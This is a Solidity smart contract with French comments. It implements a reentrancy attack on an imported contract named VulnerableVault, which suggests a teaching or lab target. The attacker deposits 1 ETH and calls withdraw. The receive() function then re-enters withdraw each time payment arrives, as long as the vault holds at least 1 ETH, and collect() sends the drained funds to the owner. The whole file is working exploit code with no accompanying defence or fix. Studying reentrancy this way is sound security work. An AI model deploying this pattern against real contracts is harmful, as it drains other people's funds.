// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {VulnerableVault} from "./VulnerableVault.sol";

/// @title Attaque par reentrancy contre VulnerableVault
contract ReentrancyAttacker {
    VulnerableVault public immutable vault;
    address public immutable owner;

    constructor(VulnerableVault _vault) {
        vault = _vault;
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.sender == owner, "Not owner");
        require(msg.value == 1 ether, "Send 1 ETH");

        vault.deposit{value: 1 ether}();
        vault.withdraw();
    }

    /// @notice L'attaquant transfère le butin sur son propre compte.
    function collect() external {
        require(msg.sender == owner, "Not owner");

        (bool success,) = payable(owner).call{value: address(this).balance}("");
        require(success, "Transfer failed");
    }

    /// @dev Chaque paiement reçu relance un retrait, tant que le coffre contient au moins 1 ETH.
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}
